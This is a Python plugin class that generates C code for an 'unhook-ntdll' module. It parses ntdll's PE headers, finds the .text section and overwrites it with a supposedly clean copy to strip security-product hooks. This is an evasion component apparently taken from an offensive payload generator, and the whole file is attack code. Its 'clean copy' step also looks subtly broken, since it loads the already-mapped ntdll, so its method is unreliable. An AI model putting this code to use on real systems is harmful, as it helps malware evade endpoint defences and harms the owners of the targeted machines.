class _unhook_ntdll:
    def __init__(self):
        self.name = "unhook-ntdll"
        self.desc = "Unhook ntdll by remapping .text section from clean copy"

    def gen_header(self):
        return "int _unhook_ntdll(void);\nvoid _cleanup_unhook(void);"

    def gen_helpers(self):
        return """
static int _find_section(unsigned char* base, unsigned int* rva, unsigned int* size) {
    if (!base || !rva || !size) return 0;

    unsigned short dos_sig = *(unsigned short*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int nt_sig = *(unsigned int*)nt_hdr;
    if (nt_sig != 0x4550) return 0;

    unsigned short num_sections = *(unsigned short*)(nt_hdr + 0x06);
    unsigned short optional_header_size = *(unsigned short*)(nt_hdr + 0x14);
    unsigned char* section_hdr = nt_hdr + 0x18 + optional_header_size;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* section = section_hdr + (i * 0x28);
        if (section[0] == '.' && section[1] == 't' && section[2] == 'e' && section[3] == 'x' && section[4] == 't') {
            *rva = *(unsigned int*)(section + 0x0C);
            *size = *(unsigned int*)(section + 0x08);
            return 1;
        }
    }
    return 0;
}
"""

    def gen_code(self, hash_target=None):
        return """
int _unhook_ntdll(void) {
    printf("[*] Getting ntdll module...\\n");
    void* pNtdll = GetModuleHandleA("ntdll.dll");
    if (!pNtdll) {
        printf("[!] Failed to get ntdll\\n");
        return 0;
    }
    printf("[+] ntdll at %p\\n", pNtdll);

    printf("[*] Loading clean ntdll from System32...\\n");
    HMODULE hClean = LoadLibraryA("C:\\\\Windows\\\\System32\\\\ntdll.dll");
    if (!hClean) {
        printf("[!] Failed to load clean ntdll\\n");
        return 0;
    }
    printf("[+] Clean ntdll at %p\\n", hClean);

    unsigned int text_rva = 0;
    unsigned int text_size = 0;

    printf("[*] Finding .text section...\\n");
    if (!_find_section((unsigned char*)pNtdll, &text_rva, &text_size)) {
        printf("[!] Failed to find .text\\n");
        FreeLibrary(hClean);
        return 0;
    }
    printf("[+] .text at RVA 0x%X, size 0x%X\\n", text_rva, text_size);

    printf("[*] Restoring .text from clean copy...\\n");
    DWORD old;
    unsigned char* dst = (unsigned char*)pNtdll + text_rva;
    unsigned char* src = (unsigned char*)hClean + text_rva;

    VirtualProtect(dst, text_size, PAGE_EXECUTE_READWRITE, &old);
    memcpy(dst, src, text_size);
    VirtualProtect(dst, text_size, old, &old);

    FreeLibrary(hClean);
    printf("[+] Unhook complete\\n");
    return 1;
}

void _cleanup_unhook(void) {
}
"""
